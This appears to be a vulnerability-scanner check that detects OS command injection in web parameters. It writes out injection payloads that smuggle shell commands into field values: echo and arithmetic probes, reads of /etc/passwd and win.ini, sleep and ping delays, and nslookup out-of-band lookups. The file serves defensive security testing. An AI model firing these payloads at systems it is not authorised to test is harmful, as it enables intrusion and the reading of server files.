// OS command injection (CWE-78): command output in the response, shell delays, plus
// {{oast:cmdi-oob}} lookups for blind cases (the out-of-band hit is filed when it arrives).

fn remediation() {
    "Do not pass user input to a shell; call programs with an argument vector and validate values against an allow-list."
}

// A POSIX shell probe that prints `t + (a * b)`; the product does not appear in the payload.
fn sh_probe(prefix, suffix) {
    let t = kg_token();
    let a = kg_rand(1000, 9999);
    let b = kg_rand(1000, 9999);
    let n = "" + (a * b);
    #{
        q: prefix + "echo " + t + "$((" + a + "*" + b + "))" + suffix,
        want: t + n,
        re: ""
    }
}

// A Windows cmd.exe probe for chained commands: prints `t + (a * b)` in `cmd /c` and batch files.
fn win_chain_probe() {
    let t = kg_token();
    let v = "v" + kg_token();
    let a = kg_rand(1000, 9999);
    let b = kg_rand(1000, 9999);
    let n = "" + (a * b);
    #{
        q: "&set /a " + v + "=" + a + "*" + b + "&call echo " + t + "%" + v + "%",
        want: t + n,
        re: ""
    }
}

// A Windows cmd.exe pipe probe: `|` starts a child shell, so `set /a` prints after `echo t`.
fn win_pipe_probe() {
    let t = kg_token();
    let a = kg_rand(1000, 9999);
    let b = kg_rand(1000, 9999);
    let n = "" + (a * b);
    #{
        q: "|echo " + t + "&set /a " + a + "*" + b,
        want: "",
        re: t + "\\s+" + n
    }
}

fn file_probe(q) {
    #{q: q, want: "", re: ""}
}

fn check(ex) {
    let found = [];
    let base = scan.probe(ex.id);
    let file_re = "root:[^:\\n]*:0:0:|\\[fonts\\]";
    let base_file = regex_is_match(file_re, base.body);
    for p in kg_points(ex, 20) {
        let hit = false;
        // Low strength takes the first three: both POSIX and Windows shells are among them.
        let probes = kg_take([
            sh_probe(";", ""),
            sh_probe("|", ""),
            win_chain_probe(),
            sh_probe("$(", ")"),
            sh_probe("`", "`"),
            sh_probe("&&", ""),
            win_pipe_probe(),
            file_probe(";cat /etc/passwd"),
            file_probe("&type %SYSTEMROOT%\\win.ini"),
            file_probe("|type %SYSTEMROOT%\\win.ini")
        ]);
        for probe in probes {
            let q = probe.q;
            let r = scan.probe(ex.id, p.id, p.value + q);
            let m = "";
            if probe.want != "" && r.body.contains(probe.want) && !base.body.contains(probe.want) {
                m = probe.want;
            } else if probe.re != "" && !regex_is_match(probe.re, base.body) {
                let f = regex_find(probe.re, r.body);
                if f != () { m = f; }
            } else if !base_file {
                let f = regex_find(file_re, r.body);
                if f != () { m = f; }
            }
            if m != "" {
                found.push(kg_issue("cmdi-output", "OS command injection", "critical", "firm", p, r,
                    "payload " + q + " → " + kg_around(r.body, m),
                    "A shell command in the value ran on the server and its output came back in the response.",
                    "78", remediation()));
                hit = true;
                break;
            }
        }
        if hit { continue; }
        let late = kg_delay_confirm(ex, p, [";sleep {s};", "|sleep {s}", "$(sleep {s})", "`sleep {s}`", "&& sleep {s} &&", "& ping -n {n} 127.0.0.1 &"], base);
        if late != () {
            found.push(kg_issue("cmdi-time", "OS command injection", "critical", "firm", p, late.r, late.evidence,
                "A shell command in the value ran on the server: the response waited as long as the command asked for.",
                "78", remediation()));
            continue;
        }
        // Blind: a DNS lookup of a fresh OAST domain.
        kg_blind(ex.id, p.id, p.value + ";nslookup {{oast:cmdi-oob}};", #{});
        kg_blind(ex.id, p.id, p.value + "$(nslookup {{oast:cmdi-oob}})", #{});
    }
    found
}
